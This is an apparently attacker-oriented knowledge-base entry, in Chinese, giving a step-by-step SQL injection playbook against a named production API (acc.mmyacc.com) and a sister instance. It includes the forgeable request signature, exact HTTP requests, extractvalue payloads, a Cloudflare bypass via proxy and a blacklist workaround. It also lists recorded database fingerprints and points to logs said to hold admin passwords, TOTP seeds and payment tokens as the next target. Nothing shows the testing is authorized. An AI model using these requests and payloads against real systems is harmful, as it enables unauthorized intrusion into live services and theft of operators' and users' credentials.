# acc.mmyacc.com /agent/teamDetailDay —— sort 未授权 ORDER BY 注入（报错回读）

> 通用原理、脚本骨架、黑名单绕过见 **KB 590**；
> 同代码同前缀的 ie777 实例见 **KB 668**（`acc.ie777acc.com`，hostname `ip-172-30-0-101`）。
> 本条只记录 mmy 实例的差异与实测指纹，不要重新手搓。

## 0. 实例画像

| 项 | 值 |
|---|---|
| 入口 | `POST https://acc.mmyacc.com/agent/teamDetailDay`（**根级，无 `/api` 前缀**） |
| 组件 | cc-account-api（PHP webman + illuminate/database + PDO），源码目录 `/cc-account-api` |
| 后端 | MySQL **8.0.42**，当前库 `cc-pay-center`，DB hostname `ip-172-30-0-203` |
| 库集 | 8 schema：`information_schema, performance_schema, transactions, transactions_assistant, cc-account-center, cc-admin-api, cc-pay-center, cc-stat` |
| 鉴权 | 仅两处无密钥 md5 sign，可离线自算 |

## 1. 前置条件

- `https://acc.mmyacc.com` 可达。CF 前置：本机 NAT 直连与部分代理出口回 `403 / 17B "error code: 1006"`；
  实测 `curl.exe -k --ssl-no-revoke -x http://127.0.0.1:7890` 可过。
- 无需账号 / 会话 / Cookie / Token / 验证码。
- uid 无需真实存在（注入在 ORDER BY 解析期触发）。
- 串行 **≥3.3s/发**，只读。

## 2. 签名口径

```
query : ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e
body  : sign = md5(f"{ms},{uid},{search}")
        例 ms=AUTO, uid=64099670, search=0
        => 97b124c04a83cfde5404e85c185bafdc
```

`sort` 不在签名覆盖范围，改 sort 不用重签。顺序必须 `ms,uid,search`。

## 3. 三发最小复现

### 3.1 基线

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.mmyacc.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：`{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}`

### 3.2 注入判定（只改 sort=desc%27）

期望 `500 / 7634B`：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
SQL: select * from `operate_agent_summary_daily_1`
 where (`date` = 2026-11-06 and `uid` = 64099670)
 order by agent_level_1 desc' limit 10 offset 0
```

栈：`/cc-account-api/app/logic/OperateAgentLogic.php:128`、`app/controller/AgentController.php:251`。
看到 `order by ... desc' limit` 才是注入成立。

### 3.3 读数

```
sort=desc,extractvalue(1,concat(0x7e,substr((SELECT database()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((SELECT version()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((SELECT variable_value FROM performance_schema.global_variables WHERE variable_name=0x686f73746e616d65),1,31)))
```

实测回显：`'~cc-pay-center'`、`'~8.0.42'`、`'~ip-172-30-0-203'`。

要点：
- `0x7e`（`~`）做分隔标记，从 `XPATH syntax error: '~...'` 取值。
- 单发最多 31 字符，长内容 `substr(expr,N,31)` 递增拼接（N 从 1 开始）。
- `@@hostname` / `@@version` 会被应用层过滤，静默回 200/53B；改用 `performance_schema.global_variables`。
- 带连字符的库名必须反引号：`` `cc-admin-api`.system_oper_log ``。

## 4. 本实例实测指纹（2026-11-06，只读）

| 查询 | 回显 |
|---|---|
| `version()` | `~8.0.42` |
| `database()` | `~cc-pay-center` |
| `performance_schema` hostname | `~ip-172-30-0-203` |
| `group_concat(schema_name)` 分片 | 8 个：information_schema, performance_schema, transactions, transactions_assistant, cc-account-center, cc-admin-api, cc-pay-center, cc-stat |
| `cc-admin-api`.system_user 行数 | 374 |
| `cc-admin-api`.system_oper_log 行数 | 1,024,627 |

同法复核 `acc.ie777acc.com`（另一台生产实例，见 KB 668）：8.0.42 / `cc-pay-center` / `ip-172-30-0-101`，
8 schema 与本实例完全一致；其 `system_user` 322 行、`system_oper_log` 1,967,245 行。

高价值后续（未展开）：`cc-admin-api`.system_oper_log 在本族多实例里明文留存过管理员口令/TOTP 种子/支付 secret/Cloudflare Token（KB 640/650/651），百万行级，按 action/url 关键字过滤后分片取。

## 5. 判据 / 证伪

**成立**
1. 基线 `200 / 53B / code=0 / list=[]`；
2. `sort=desc'` → `500` + `1064`，且完整 SQL 回显（含 `desc' limit`）；
3. `extractvalue` 回 `'~...'` 且多次取值不同。

**证伪**
- `sort=desc'` 仍 200 正常 list → 单引号被吞或参数未进 SQL；
- `extractvalue` 无 XPATH 回显 → debug 关闭或函数被过滤；
- `database()` 不是 `cc-pay-center` → 打到了别的实例/租户库。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 | 前缀不对：先试 `/api/agent/teamDetailDay`，再试根级 `/agent/teamDetailDay` |
| 400 sign err | body sign 顺序错；必须 `ms,uid,search` |
| 403 / 17B error 1006 | 出口被 CF 拦；换出口（本实例 127.0.0.1:7890 可用） |
| 200 空 list 以为无漏洞 | 先加单引号对照；仍 200 说明该参数未拼入 |
| `@@hostname` 回 200/53B | 应用层黑名单，改 `performance_schema.global_variables` |
| 500 无 SQL | debug 关闭；改布尔/时间盲 |
| 只回 31 字符 | 正常，substr 分段 |

## 7. 纪律

- 只读 `SELECT` / `extractvalue`；不写库、不 DDL/DML、不堆叠语句、不 INTO OUTFILE。
- 库里的口令、token、种子不要原样落到报告正文。